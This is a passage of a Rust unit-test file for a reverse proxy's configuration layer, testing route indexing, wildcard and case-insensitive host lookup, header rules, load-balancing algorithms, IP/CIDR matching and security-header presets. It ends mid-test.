use super::*;
use chrono::Utc;
use lorica_config::models::*;
use std::collections::HashMap;

pub(super) fn make_route(id: &str, hostname: &str, path: &str, enabled: bool) -> Route {
    let now = Utc::now();
    Route {
        id: id.into(),
        hostname: hostname.into(),
        path_prefix: path.into(),
        certificate_id: None,
        load_balancing: LoadBalancing::RoundRobin,
        waf_enabled: false,
        waf_mode: WafMode::Detection,
        enabled,
        force_https: false,
        redirect_hostname: None,
        redirect_to: None,
        hostname_aliases: Vec::new(),
        proxy_headers: std::collections::HashMap::new(),
        response_headers: std::collections::HashMap::new(),
        security_headers: "moderate".to_string(),
        connect_timeout_s: 5,
        read_timeout_s: 60,
        send_timeout_s: 60,
        strip_path_prefix: None,
        add_path_prefix: None,
        path_rewrite_pattern: None,
        path_rewrite_replacement: None,
        access_log_enabled: true,
        proxy_headers_remove: Vec::new(),
        response_headers_remove: Vec::new(),
        max_request_body_bytes: None,
        websocket_enabled: true,
        rate_limit_rps: None,
        rate_limit_burst: None,
        ip_allowlist: Vec::new(),
        ip_denylist: Vec::new(),
        cors_allowed_origins: Vec::new(),
        cors_allowed_methods: Vec::new(),
        cors_max_age_s: None,
        compression_enabled: false,
        compression_encodings: lorica_config::models::default_compression_encodings(),
        compression_gzip_level: lorica_config::models::DEFAULT_COMPRESSION_LEVEL,
        compression_brotli_level: lorica_config::models::DEFAULT_COMPRESSION_LEVEL,
        compression_zstd_level: lorica_config::models::DEFAULT_COMPRESSION_LEVEL,
        retry_attempts: None,
        cache_enabled: false,
        cache_ttl_s: 300,
        cache_max_bytes: 52428800,
        max_connections: None,
        slowloris_threshold_ms: 5000,
        auto_ban_threshold: None,
        auto_ban_duration_s: 3600,
        path_rules: vec![],
        return_status: None,
        sticky_session: false,
        basic_auth_username: None,
        basic_auth_password_hash: None,
        stale_while_revalidate_s: 10,
        stale_if_error_s: 60,
        retry_on_methods: vec![],
        maintenance_mode: false,
        error_page_html: None,
        cache_vary_headers: vec![],
        header_rules: vec![],
        traffic_splits: vec![],
        forward_auth: None,
        mirror: None,
        response_rewrite: None,
        mtls: None,
        rate_limit: None,
        geoip: None,
        bot_protection: None,
        group_name: String::new(),
        node_selector: Vec::new(),
        ai_bot_policy: None,
        ai_bot_spoofed_fallback: None,
        serve_robots_txt: false,
        case_insensitive_paths: false,
        managed_by: None,
        waf_body_scan_max_bytes: None,
        created_at: now,
        updated_at: now,
    }
}

fn make_backend(id: &str, addr: &str) -> Backend {
    let now = Utc::now();
    Backend {
        id: id.into(),
        address: addr.into(),
        name: String::new(),
        group_name: String::new(),
        weight: 100,
        health_status: HealthStatus::Healthy,
        health_check_enabled: true,
        health_check_interval_s: 10,
        health_check_port: None,
        health_check_path: None,
        health_check: lorica_config::models::HealthCheck::TcpConnect,
        lifecycle_state: LifecycleState::Normal,
        active_connections: 0,
        tls_upstream: false,
        tls_skip_verify: false,
        managed_by: None,
        tls_sni: None,
        h2_upstream: false,
        created_at: now,
        updated_at: now,
    }
}

fn make_certificate(id: &str, domain: &str) -> Certificate {
    let now = Utc::now();
    Certificate {
        id: id.into(),
        domain: domain.into(),
        san_domains: vec![],
        fingerprint: "sha256:test".into(),
        cert_pem: "cert".into(),
        key_pem: "key".into(),
        issuer: "test".into(),
        not_before: now,
        not_after: now,
        is_acme: false,
        acme_auto_renew: false,
        created_at: now,
        acme_method: None,

        acme_dns_provider_id: None,
        adcs_authority_id: None,
        adcs_template: None,
        adcs_template_oid: None,
        adcs_request_id: None,
        acme_contact_email: None,
        issuer_cert_pem: None,
    }
}

#[test]
fn test_from_store_empty() {
    let config = ProxyConfig::from_store(
        vec![],
        vec![],
        vec![],
        vec![],
        ProxyConfigGlobals::default(),
    );
    assert!(config.routes_by_host.is_empty());
}

/// The routes a snapshot serves are every enabled route, the ones served
/// under `*.` names only included: the reload keeps their mirror
/// semaphores and request series by this set, and a wildcard route
/// left out of it lost its semaphore on every reload.
#[test]
fn route_ids_names_every_served_route_wildcards_included() {
    let mut aliased = make_route("aliased", "a.example.com", "/", true);
    aliased.hostname_aliases = vec!["*.b.example.com".to_string()];
    let config = ProxyConfig::from_store(
        vec![
            make_route("exact", "example.com", "/", true),
            make_route("wildcard", "*.example.com", "/", true),
            aliased,
            make_route("disabled", "c.example.com", "/", false),
        ],
        vec![],
        vec![],
        vec![],
        ProxyConfigGlobals::default(),
    );
    assert!(
        !config.wildcard_routes.is_empty(),
        "the wildcard route is indexed apart from the exact names"
    );
    assert_eq!(
        config.route_ids(),
        std::collections::HashSet::from(["exact", "wildcard", "aliased"])
    );
}

/// A reload that keeps a route served under `*.` names only keeps its
/// mirror semaphore, and with it the permits its mirrors in flight hold.
/// Rebuilt free, the semaphore would admit a full new set of mirrors
/// beside those.
#[test]
fn a_reload_keeps_the_mirror_semaphore_of_a_wildcard_only_route() {
    let _commits = super::ai_bot_merged::TEST_HANDLE_WRITERS.blocking_lock();
    let route_id = lorica_config::store::new_id();
    let serving = || {
        ProxyConfig::from_store(
            vec![make_route(&route_id, "*.mirrored.example.com", "/", true)],
            vec![],
            vec![],
            vec![],
            ProxyConfigGlobals::default(),
        )
    };
    let proxy_config = Arc::new(arc_swap::ArcSwap::from_pointee(serving()));
    let semaphore = super::mirror_rewrite::route_mirror_semaphore(&route_id, 2);
    let in_flight = Arc::clone(&semaphore)
        .try_acquire_owned()
        .expect("a permit is free");

    crate::reload::commit_prepared_reload(
        &proxy_config,
        None,
        crate::reload::PreparedReload {
            config: serving(),
            connection_allow_cidrs: vec![],
            connection_deny_cidrs: vec![],
            connection_limits_per_ip: None,
            proxy_protocol: None,
            mtls_fingerprint_drift: None,
        },
    );

    let after = super::mirror_rewrite::route_mirror_semaphore(&route_id, 2);
    assert!(
        Arc::ptr_eq(&semaphore, &after),
        "the reload rebuilt the semaphore of a route it kept"
    );
    assert_eq!(after.available_permits(), 1);
    drop(in_flight);
}

#[test]
fn test_from_store_single_route_with_backend() {
    let route = make_route("r1", "example.com", "/", true);
    let backend = make_backend("b1", "10.0.0.1:8080");
    let links = vec![("r1".into(), "b1".into())];

    let config = ProxyConfig::from_store(
        vec![route],
        vec![backend],
        vec![],
        links,
        ProxyConfigGlobals::default(),
    );
    let entries = config.routes_by_host.get("example.com").unwrap();
    assert_eq!(entries.len(), 1);
    assert_eq!(entries[0].backends.len(), 1);
    assert_eq!(entries[0].backends[0].address, "10.0.0.1:8080");
}

#[test]
fn test_from_store_disabled_routes_excluded() {
    let r1 = make_route("r1", "example.com", "/", true);
    let r2 = make_route("r2", "disabled.com", "/", false);

    let config = ProxyConfig::from_store(
        vec![r1, r2],
        vec![],
        vec![],
        vec![],
        ProxyConfigGlobals::default(),
    );
    assert!(config.routes_by_host.contains_key("example.com"));
    assert!(!config.routes_by_host.contains_key("disabled.com"));
}

#[test]
fn test_from_store_longest_path_prefix_first() {
    let r1 = make_route("r1", "example.com", "/", true);
    let r2 = make_route("r2", "example.com", "/api", true);
    let r3 = make_route("r3", "example.com", "/api/v1", true);

    let config = ProxyConfig::from_store(
        vec![r1, r2, r3],
        vec![],
        vec![],
        vec![],
        ProxyConfigGlobals::default(),
    );
    let entries = config.routes_by_host.get("example.com").unwrap();
    assert_eq!(entries.len(), 3);
    assert_eq!(entries[0].route.path_prefix, "/api/v1");
    assert_eq!(entries[1].route.path_prefix, "/api");
    assert_eq!(entries[2].route.path_prefix, "/");
}

#[test]
fn test_from_store_route_without_backends() {
    let route = make_route("r1", "example.com", "/", true);

    let config = ProxyConfig::from_store(
        vec![route],
        vec![],
        vec![],
        vec![],
        ProxyConfigGlobals::default(),
    );
    let entries = config.routes_by_host.get("example.com").unwrap();
    assert!(entries[0].backends.is_empty());
}

#[test]
fn test_from_store_certificate_association() {
    let mut route = make_route("r1", "example.com", "/", true);
    route.certificate_id = Some("c1".into());
    let cert = make_certificate("c1", "example.com");

    let config = ProxyConfig::from_store(
        vec![route],
        vec![],
        vec![cert],
        vec![],
        ProxyConfigGlobals::default(),
    );
    let entries = config.routes_by_host.get("example.com").unwrap();
    assert!(entries[0].certificate.is_some());
    assert_eq!(
        entries[0].certificate.as_ref().unwrap().domain,
        "example.com"
    );
}

#[test]
fn test_from_store_missing_certificate_is_none() {
    let mut route = make_route("r1", "example.com", "/", true);
    route.certificate_id = Some("nonexistent".into());

    let config = ProxyConfig::from_store(
        vec![route],
        vec![],
        vec![],
        vec![],
        ProxyConfigGlobals::default(),
    );
    let entries = config.routes_by_host.get("example.com").unwrap();
    assert!(entries[0].certificate.is_none());
}

#[test]
fn test_from_store_header_rules_precompile_regex_and_resolve_backends() {
    use lorica_config::models::{HeaderMatchType, HeaderRule};
    let mut route = make_route("r1", "example.com", "/", true);
    route.header_rules = vec![
        HeaderRule {
            header_name: "X-Tenant".into(),
            match_type: HeaderMatchType::Exact,
            value: "acme".into(),
            backend_ids: vec!["b-acme".into()],
        },
        HeaderRule {
            header_name: "User-Agent".into(),
            match_type: HeaderMatchType::Regex,
            value: r"^Mobile".into(),
            backend_ids: vec!["b-mobile".into(), "b-mobile2".into()],
        },
        HeaderRule {
            // Flag rule: matches but keeps route defaults.
            header_name: "X-Dark-Mode".into(),
            match_type: HeaderMatchType::Exact,
            value: "on".into(),
            backend_ids: vec![],
        },
        HeaderRule {
            // Broken regex: rule must load (warning logged), but the
            // precompiled entry for it is None, so it never matches.
            header_name: "X-Bad".into(),
            match_type: HeaderMatchType::Regex,
            value: "(unclosed".into(),
            backend_ids: vec!["b-whatever".into()],
        },
        HeaderRule {
            // Dangling backend id: gets filtered out on resolution.
            // The rule itself is retained (so operators can fix it
            // later) but with an empty resolved list, which normalises
            // to `None` (match-but-keep-defaults) in RouteEntry.
            header_name: "X-Dangling".into(),
            match_type: HeaderMatchType::Exact,
            value: "yes".into(),
            backend_ids: vec!["does-not-exist".into()],
        },
    ];

    let b_acme = make_backend("b-acme", "10.0.1.1:80");
    let b_mobile = make_backend("b-mobile", "10.0.2.1:80");
    let b_mobile2 = make_backend("b-mobile2", "10.0.2.2:80");
    let b_default = make_backend("b-default", "10.0.0.1:80");
    let links = vec![("r1".into(), "b-default".into())];

    let config = ProxyConfig::from_store(
        vec![route],
        vec![b_acme, b_mobile, b_mobile2, b_default],
        vec![],
        links,
        ProxyConfigGlobals::default(),
    );
    let entry = &config.routes_by_host.get("example.com").unwrap()[0];

    // Regex precompile: index 1 (Mobile) must be Some, index 3 (bad)
    // must be None, Exact/Prefix indices are always None.
    assert!(
        entry.header_rule_regexes[0].is_none(),
        "Exact rule -> no regex"
    );
    assert!(
        entry.header_rule_regexes[1].is_some(),
        "Regex rule compiles"
    );
    assert!(
        entry.header_rule_regexes[2].is_none(),
        "Exact rule -> no regex"
    );
    assert!(
        entry.header_rule_regexes[3].is_none(),
        "broken regex was logged-and-disabled, not propagated"
    );

    // Backend resolution:
    //  - b-acme -> 1 backend
    //  - b-mobile+b-mobile2 -> 2 backends
    //  - empty backend_ids -> None
    //  - dangling backend id -> filtered to empty, normalised to None
    assert_eq!(entry.header_rule_backends[0].as_ref().unwrap().len(), 1);
    assert_eq!(entry.header_rule_backends[1].as_ref().unwrap().len(), 2);
    assert!(
        entry.header_rule_backends[2].is_none(),
        "flag rule: keep defaults"
    );
    assert!(
        entry.header_rule_backends[4].is_none(),
        "all backend_ids dangling -> normalised to None"
    );
}

#[test]
fn test_from_store_multiple_backends_per_route() {
    let route = make_route("r1", "example.com", "/", true);
    let b1 = make_backend("b1", "10.0.0.1:8080");
    let b2 = make_backend("b2", "10.0.0.2:8080");
    let links = vec![("r1".into(), "b1".into()), ("r1".into(), "b2".into())];

    let config = ProxyConfig::from_store(
        vec![route],
        vec![b1, b2],
        vec![],
        links,
        ProxyConfigGlobals::default(),
    );
    let entries = config.routes_by_host.get("example.com").unwrap();
    assert_eq!(entries[0].backends.len(), 2);
}

#[test]
fn test_from_store_multiple_hosts() {
    let r1 = make_route("r1", "foo.com", "/", true);
    let r2 = make_route("r2", "bar.com", "/", true);

    let config = ProxyConfig::from_store(
        vec![r1, r2],
        vec![],
        vec![],
        vec![],
        ProxyConfigGlobals::default(),
    );
    assert_eq!(config.routes_by_host.len(), 2);
    assert!(config.routes_by_host.contains_key("foo.com"));
    assert!(config.routes_by_host.contains_key("bar.com"));
}

#[test]
fn test_from_store_dangling_backend_link_ignored() {
    let route = make_route("r1", "example.com", "/", true);
    let links = vec![("r1".into(), "nonexistent-backend".into())];

    let config = ProxyConfig::from_store(
        vec![route],
        vec![],
        vec![],
        links,
        ProxyConfigGlobals::default(),
    );
    let entries = config.routes_by_host.get("example.com").unwrap();
    assert!(entries[0].backends.is_empty());
}

#[test]
fn test_smooth_wrr_distribution() {
    // 3 backends with equal weight: should distribute evenly
    let state = SmoothWrrState::new(0);
    let backends: Vec<(&str, i64)> = vec![
        ("10.0.0.1:80", 100),
        ("10.0.0.2:80", 100),
        ("10.0.0.3:80", 100),
    ];
    let mut counts = [0usize; 3];
    for _ in 0..30 {
        let idx = state.next(&backends);
        counts[idx] += 1;
    }
    // Each should get exactly 10 with equal weights
    assert_eq!(counts[0], 10);
    assert_eq!(counts[1], 10);
    assert_eq!(counts[2], 10);
}

#[test]
fn test_smooth_wrr_weighted() {
    // Weights 5,3,2: should distribute proportionally
    let state = SmoothWrrState::new(0);
    let backends: Vec<(&str, i64)> =
        vec![("10.0.0.1:80", 5), ("10.0.0.2:80", 3), ("10.0.0.3:80", 2)];
    let mut counts = [0usize; 3];
    for _ in 0..10 {
        let idx = state.next(&backends);
        counts[idx] += 1;
    }
    assert_eq!(counts[0], 5);
    assert_eq!(counts[1], 3);
    assert_eq!(counts[2], 2);
}

#[test]
fn test_smooth_wrr_worker_offset() {
    // Two workers with different offsets should start on different backends
    let state0 = SmoothWrrState::new(0);
    let state1 = SmoothWrrState::new(1);
    let backends: Vec<(&str, i64)> = vec![
        ("10.0.0.1:80", 100),
        ("10.0.0.2:80", 100),
        ("10.0.0.3:80", 100),
    ];
    let first0 = state0.next(&backends);
    let first1 = state1.next(&backends);
    assert_ne!(
        first0, first1,
        "different workers should start on different backends"
    );
}

// ---- Least Connections ----

/// One `select_index` call over `backends` on fresh round-robin and
/// latency state, with no client IP.
fn select_once(
    algorithm: &LoadBalancing,
    backends: &[Backend],
    connections: &BackendConnections,
    seed: u64,
) -> usize {
    let refs: Vec<&Backend> = backends.iter().collect();
    let wrr = SmoothWrrState::new(0);
    let ewma = EwmaTracker::new();
    lb::select_index(
        algorithm,
        &refs,
        None,
        None,
        seed,
        lb::SelectionState {
            wrr: &wrr,
            ewma: &ewma,
            connections,
        },
    )
}

#[test]
fn test_least_conn_selects_backend_with_fewest_connections() {
    let bc = BackendConnections::new();
    bc.increment("10.0.0.1:80");
    bc.increment("10.0.0.1:80");
    bc.increment("10.0.0.1:80");
    bc.increment("10.0.0.2:80");

    let backends = [
        make_backend("b1", "10.0.0.1:80"),
        make_backend("b2", "10.0.0.2:80"),
        make_backend("b3", "10.0.0.3:80"),
    ];

    for seed in 0..8 {
        assert_eq!(
            select_once(&LoadBalancing::LeastConn, &backends, &bc, seed),
            2,
            "the backend with no connection, whatever the seed"
        );
    }
    bc.increment("10.0.0.3:80");
    bc.increment("10.0.0.3:80");
    assert_eq!(
        select_once(&LoadBalancing::LeastConn, &backends, &bc, 0),
        1,
        "the fewest moves with the counts"
    );
}

#[test]
fn test_least_conn_with_equal_connections() {
    let bc = BackendConnections::new();
    let backends = [
        make_backend("b1", "10.0.0.1:80"),
        make_backend("b2", "10.0.0.2:80"),
    ];
    assert_eq!(
        select_once(&LoadBalancing::LeastConn, &backends, &bc, 0),
        0,
        "a tie at zero goes to the first backend"
    );
    bc.increment("10.0.0.1:80");
    bc.increment("10.0.0.2:80");
    assert_eq!(
        select_once(&LoadBalancing::LeastConn, &backends, &bc, 0),
        0,
        "a tie above zero goes to the first backend too"
    );
}

// ---- pick_consistent_hash ----

#[test]
fn test_pick_consistent_hash_is_sticky_for_same_client() {
    let backends: [(&str, i32); 3] = [
        ("10.0.0.1:8080", 1),
        ("10.0.0.2:8080", 1),
        ("10.0.0.3:8080", 1),
    ];
    let a = pick_consistent_hash(&backends, Some("203.0.113.5")).unwrap();
    let b = pick_consistent_hash(&backends, Some("203.0.113.5")).unwrap();
    assert_eq!(a, b, "same client IP must hash to the same backend");
}

#[test]
fn test_pick_consistent_hash_spreads_distinct_clients() {
    let backends: [(&str, i32); 3] = [
        ("10.0.0.1:8080", 1),
        ("10.0.0.2:8080", 1),
        ("10.0.0.3:8080", 1),
    ];
    // Probe a wide spread of IPs; at least two distinct backends must be
    // hit. (We do not assert uniform 1/3 because ketama is not uniform on
    // tiny samples, but a single-bucket-only outcome would mean the ring
    // collapsed to one node.)
    let mut seen: std::collections::HashSet<usize> = std::collections::HashSet::new();
    for i in 0..100u32 {
        let ip: String = format!("203.0.113.{}", i % 254 + 1);
        seen.insert(pick_consistent_hash(&backends, Some(&ip)).unwrap());
    }
    assert!(
        seen.len() >= 2,
        "consistent hash collapsed to a single bucket: {seen:?}",
    );
}

#[test]
fn test_pick_consistent_hash_returns_none_without_client_ip() {
    let backends: [(&str, i32); 2] = [("10.0.0.1:8080", 1), ("10.0.0.2:8080", 1)];
    assert!(pick_consistent_hash(&backends, None).is_none());
    assert!(pick_consistent_hash(&backends, Some("")).is_none());
}

/// A pool of backends named by hostname used to fall back to round
/// robin: no address parsed as a socket address, so the ring was empty.
#[test]
fn test_pick_consistent_hash_keys_a_hostname_pool_by_name() {
    let backends: [(&str, i32); 3] = [
        ("app-1.internal.example.org:8080", 1),
        ("app-2.internal.example.org:8080", 1),
        ("app-3.internal.example.org:8080", 1),
    ];
    let mut seen: std::collections::HashSet<usize> = std::collections::HashSet::new();
    for i in 0..100u32 {
        let ip: String = format!("203.0.113.{}", i % 254 + 1);
        let first = pick_consistent_hash(&backends, Some(&ip)).expect("hashed by name");
        assert_eq!(
            pick_consistent_hash(&backends, Some(&ip)),
            Some(first),
            "the same client sticks to the same backend"
        );
        seen.insert(first);
    }
    assert!(seen.len() >= 2, "the ring holds every name: {seen:?}");

    // A mixed pool keeps every member on the ring.
    let mixed: [(&str, i32); 2] = [("10.0.0.1:8080", 1), ("app.internal.example.org:8080", 1)];
    let mut hit: std::collections::HashSet<usize> = std::collections::HashSet::new();
    for i in 0..100u32 {
        let ip: String = format!("198.51.100.{}", i % 254 + 1);
        hit.insert(pick_consistent_hash(&mixed, Some(&ip)).expect("hashed"));
    }
    assert_eq!(hit.len(), 2, "both members are reachable: {hit:?}");
}

#[test]
fn test_pick_consistent_hash_stable_when_unselected_backend_removed() {
    let full: [(&str, i32); 3] = [
        ("10.0.0.1:8080", 1),
        ("10.0.0.2:8080", 1),
        ("10.0.0.3:8080", 1),
    ];
    let client: &str = "203.0.113.42";
    let picked: usize = pick_consistent_hash(&full, Some(client)).unwrap();
    let picked_addr: &str = full[picked].0;

    // Drop a different backend than the one picked. The chosen address
    // must still be picked - that is the whole point of consistent
    // hashing vs hash-modulo-N.
    let other_idx: usize = (0..3).find(|i| *i != picked).expect("3 buckets");
    let reduced: Vec<(&str, i32)> = full
        .iter()
        .enumerate()
        .filter(|(i, _)| *i != other_idx)
        .map(|(_, b)| *b)
        .collect();
    let picked_after: usize = pick_consistent_hash(&reduced, Some(client)).unwrap();
    assert_eq!(reduced[picked_after].0, picked_addr);
}

#[test]
fn test_proxy_config_default_is_empty() {
    let config = ProxyConfig::default();
    assert!(config.routes_by_host.is_empty());
}

// ---- BackendConnections ----

#[test]
fn test_backend_connections_increment_decrement() {
    let bc = BackendConnections::new();
    bc.increment("10.0.0.1:8080");
    bc.increment("10.0.0.1:8080");
    assert_eq!(bc.get("10.0.0.1:8080"), 2);

    bc.decrement("10.0.0.1:8080");
    assert_eq!(bc.get("10.0.0.1:8080"), 1);
}

#[test]
fn test_backend_connections_unknown_backend() {
    let bc = BackendConnections::new();
    assert_eq!(bc.get("nonexistent:8080"), 0);
}

#[test]
fn test_backend_connections_multiple_backends() {
    let bc = BackendConnections::new();
    bc.increment("10.0.0.1:8080");
    bc.increment("10.0.0.2:8080");
    bc.increment("10.0.0.2:8080");
    assert_eq!(bc.get("10.0.0.1:8080"), 1);
    assert_eq!(bc.get("10.0.0.2:8080"), 2);
}

// ---- EWMA Tracker ----

#[test]
fn test_ewma_tracker_default_score() {
    let tracker = EwmaTracker::new();
    assert_eq!(tracker.get_score("10.0.0.1:8080"), 0.0);
}

#[test]
fn test_ewma_tracker_record_updates_score() {
    let tracker = EwmaTracker::new();
    tracker.record("10.0.0.1:8080", 100.0);
    assert!(tracker.get_score("10.0.0.1:8080") > 0.0);
}

#[test]
fn test_ewma_tracker_selects_lowest_score() {
    let tracker = EwmaTracker::new();
    // Backend 1: high latency
    for _ in 0..10 {
        tracker.record("10.0.0.1:8080", 5000.0);
    }
    // Backend 2: low latency
    for _ in 0..10 {
        tracker.record("10.0.0.2:8080", 100.0);
    }

    let b1 = make_backend("b1", "10.0.0.1:8080");
    let b2 = make_backend("b2", "10.0.0.2:8080");
    let backends = vec![&b1, &b2];

    let selected = tracker.select_best(&backends);
    assert_eq!(selected, 1, "Should select the faster backend (index 1)");
}

#[test]
fn test_ewma_tracker_explores_unscored_bounded() {
    // Backend 1 scored (slow); backend 2 left unscored. Exploit must keep
    // picking the only scored backend; the unscored one is only *explored*
    // ~1 call in EXPLORE_EVERY, never stampeded.
    let tracker = EwmaTracker::new();
    tracker.record("10.0.0.1:8080", 5000.0);

    let b1 = make_backend("b1", "10.0.0.1:8080");
    let b2 = make_backend("b2", "10.0.0.2:8080");
    let backends = vec![&b1, &b2];

    let mut picks = [0usize; 2];
    for _ in 0..20 {
        picks[tracker.select_best(&backends)] += 1;
    }
    // Tickets 0 and 10 explore the unscored backend (index 1); the other 18
    // exploit the only scored backend (index 0).
    assert_eq!(
        picks[1], 2,
        "unscored backend explored on exactly 2 of 20 calls"
    );
    assert_eq!(picks[0], 18, "exploit picks the scored backend the rest");
}

#[test]
fn test_ewma_tracker_cold_start_spreads() {
    // Nothing scored yet: selection must spread across all backends rather
    // than stampeding index 0 (the old unwrap_or(0.0) thundering herd).
    let tracker = EwmaTracker::new();
    let b0 = make_backend("b0", "10.0.0.1:8080");
    let b1 = make_backend("b1", "10.0.0.2:8080");
    let b2 = make_backend("b2", "10.0.0.3:8080");
    let backends = vec![&b0, &b1, &b2];

    let mut picks = [0usize; 3];
    for _ in 0..30 {
        picks[tracker.select_best(&backends)] += 1;
    }
    for (i, &p) in picks.iter().enumerate() {
        assert!(p >= 8, "backend {i} under-served at cold start: {p}/30");
    }
}

#[test]
fn test_ewma_tracker_decay() {
    let tracker = EwmaTracker::new();
    // Record very high latency
    tracker.record("10.0.0.1:8080", 10000.0);
    let score_after_high = tracker.get_score("10.0.0.1:8080");

    // Record many low latency samples (should decay the high score)
    for _ in 0..20 {
        tracker.record("10.0.0.1:8080", 50.0);
    }
    let score_after_low = tracker.get_score("10.0.0.1:8080");

    assert!(
        score_after_low < score_after_high,
        "Score should decrease after low-latency samples ({score_after_low} < {score_after_high})"
    );
}

#[test]
fn test_ewma_tracker_empty_backends() {
    let tracker = EwmaTracker::new();
    let backends: Vec<&Backend> = vec![];
    assert_eq!(tracker.select_best(&backends), 0);
}

// ---- Hostname Aliases ----

#[test]
fn test_from_store_hostname_aliases_indexed() {
    let mut route = make_route("r1", "example.com", "/", true);
    route.hostname_aliases = vec!["www.example.com".into(), "alias.example.com".into()];

    let config = ProxyConfig::from_store(
        vec![route],
        vec![],
        vec![],
        vec![],
        ProxyConfigGlobals::default(),
    );
    assert!(config.routes_by_host.contains_key("example.com"));
    assert!(config.routes_by_host.contains_key("www.example.com"));
    assert!(config.routes_by_host.contains_key("alias.example.com"));

    // All point to the same route
    let primary = &config.routes_by_host["example.com"][0];
    let alias = &config.routes_by_host["www.example.com"][0];
    assert_eq!(primary.route.id, alias.route.id);
}

// ---- IP Matching ----

/// Mirror the request path: precompile the allow/deny patterns once, then
/// test containment of a client IP the way `check_ip_allow_deny` does.
fn ip_in(ip: &str, patterns: &[&str]) -> bool {
    let owned: Vec<String> = patterns.iter().map(|s| (*s).to_string()).collect();
    let nets = super::filters::compile_ip_patterns(&owned);
    ip.parse::<std::net::IpAddr>()
        .ok()
        .is_some_and(|a| nets.iter().any(|n| n.contains(&a)))
}

#[test]
fn test_ip_matches_exact() {
    assert!(ip_in("192.168.1.1", &["192.168.1.1"]));
    assert!(!ip_in("192.168.1.1", &["192.168.1.2"]));
}

#[test]
fn test_ip_matches_cidr_prefix() {
    assert!(ip_in("192.168.1.100", &["192.168.1.0/24"]));
    assert!(ip_in("192.168.1.1", &["192.168.1.0/24"]));
    assert!(!ip_in("192.168.2.1", &["192.168.1.0/24"]));
    assert!(!ip_in("10.0.0.1", &["192.168.1.0/24"]));
    // Regression: a bare IP compiles to a host route (/32), so it contains
    // only its exact address - 10.1.2.3 must not match 10.1.2.30/32.
    assert!(!ip_in("10.1.2.3", &["10.1.2.30/32"]));
}

// ---- Security Presets in ProxyConfig ----

#[test]
fn test_proxy_config_has_builtin_presets_by_default() {
    let config = ProxyConfig::from_store(
        vec![],
        vec![],
        vec![],
        vec![],
        ProxyConfigGlobals::default(),
    );
    let names: Vec<&str> = config
        .security_presets
        .iter()
        .map(|p| p.name.as_str())
        .collect();
    assert!(names.contains(&"strict"));
    assert!(names.contains(&"moderate"));
    assert!(names.contains(&"none"));
}

#[test]
fn test_proxy_config_custom_preset_added() {
    let custom = lorica_config::models::SecurityHeaderPreset {
        name: "api-only".to_string(),
        headers: std::collections::HashMap::from([(
            "X-Custom-Header".to_string(),
            "yes".to_string(),
        )]),
    };
    let config = ProxyConfig::from_store(
        vec![],
        vec![],
        vec![],
        vec![],
        ProxyConfigGlobals {
            custom_security_presets: vec![custom],
            ..Default::default()
        },
    );
    let found = config
        .security_presets
        .iter()
        .find(|p| p.name == "api-only");
    assert!(found.is_some());
    assert_eq!(found.unwrap().headers["X-Custom-Header"], "yes");
}

#[test]
fn test_proxy_config_custom_preset_overrides_builtin() {
    let custom_strict = lorica_config::models::SecurityHeaderPreset {
        name: "strict".to_string(),
        headers: std::collections::HashMap::from([(
            "X-Frame-Options".to_string(),
            "SAMEORIGIN".to_string(),
        )]),
    };
    let config = ProxyConfig::from_store(
        vec![],
        vec![],
        vec![],
        vec![],
        ProxyConfigGlobals {
            custom_security_presets: vec![custom_strict],
            ..Default::default()
        },
    );
    let strict = config
        .security_presets
        .iter()
        .find(|p| p.name == "strict")
        .unwrap();
    // The custom override should have replaced the builtin
    assert_eq!(strict.headers["X-Frame-Options"], "SAMEORIGIN");
    // And should NOT have the builtin headers that were not in the override
    assert!(!strict.headers.contains_key("Content-Security-Policy"));
}

// ---- Wildcard Hostname Matching ----

#[test]
fn test_wildcard_hostname_matching() {
    let route = make_route("r1", "*.example.com", "/", true);
    let config = ProxyConfig::from_store(
        vec![route],
        vec![],
        vec![],
        vec![],
        ProxyConfigGlobals::default(),
    );

    // Should match subdomains
    assert!(config.find_route("foo.example.com", "/").is_some());
    assert!(config.find_route("bar.example.com", "/").is_some());

    // Should NOT match bare domain
    assert!(config.find_route("example.com", "/").is_none());

    // Should NOT match deeper subdomains? (depends on implementation)
    // *.example.com should match a.example.com but implementation may vary
}

#[test]
fn test_exact_match_takes_precedence_over_wildcard() {
    let r1 = make_route("r1", "*.example.com", "/", true);
    let r2 = make_route("r2", "specific.example.com", "/", true);
    let config = ProxyConfig::from_store(
        vec![r1, r2],
        vec![],
        vec![],
        vec![],
        ProxyConfigGlobals::default(),
    );

    let entry = config.find_route("specific.example.com", "/").unwrap();
    assert_eq!(entry.route.id, "r2"); // exact match wins

    let entry = config.find_route("other.example.com", "/").unwrap();
    assert_eq!(entry.route.id, "r1"); // wildcard matches
}

#[test]
fn the_prefix_strip_matches_as_the_route_selection_matched() {
    let mut route = make_route("r1", "example.com", "/api", true);
    route.strip_path_prefix = Some("/api".into());
    // Case-sensitive, as every route is by default: only the stored
    // spelling is stripped.
    for (sent, forwarded) in [
        ("/api/x", "/x"),
        ("/api", "/"),
        ("/apix", "/x"),
        ("/API/x", "/API/x"),
        ("/other", "/other"),
    ] {
        assert_eq!(path_after_strip(sent, &route), forwarded, "{sent}");
    }
    // A route that folds case is selected for `/API/x`, and strips it.
    route.case_insensitive_paths = true;
    for (sent, forwarded) in [
        ("/api/x", "/x"),
        ("/API/x", "/x"),
        ("/Api", "/"),
        ("/other", "/other"),
    ] {
        assert_eq!(path_after_strip(sent, &route), forwarded, "{sent}");
    }
    // An encoded octet strips in either hex case, as it selects.
    route.case_insensitive_paths = false;
    route.strip_path_prefix = Some("/caf%C3%A9".into());
    assert_eq!(path_after_strip("/caf%c3%a9/menu", &route), "/menu");
    route.strip_path_prefix = None;
    assert!(matches!(
        path_after_strip("/api/x", &route),
        std::borrow::Cow::Borrowed("/api/x")
    ));
}

#[test]
fn a_host_finds_its_route_whatever_its_case_and_root_dot() {
    // RFC 9110: a host name is case-insensitive, and the absolute name
    // with its root dot is the same host. Either spelling used to miss
    // the exact route and fall to the wildcard.
    let config = ProxyConfig::from_store(
        vec![
            make_route("wild", "*.example.com", "/", true),
            make_route("exact", "app.example.com", "/", true),
        ],
        vec![],
        vec![],
        vec![],
        ProxyConfigGlobals::default(),
    );
    for host in ["app.example.com", "App.Example.COM", "app.example.com."] {
        let entry = config.find_route(host, "/").expect(host);
        assert_eq!(entry.route.id, "exact", "{host}");
    }
    let entry = config.find_route("Other.EXAMPLE.com.", "/").expect("wild");
    assert_eq!(entry.route.id, "wild");
}

#[test]
fn the_request_host_drops_its_port_and_is_looked_up_canonical() {
    let config = ProxyConfig::from_store(
        vec![
            make_route("exact", "app.example.com", "/", true),
            make_route("v6", "[2001:db8::1]", "/", true),
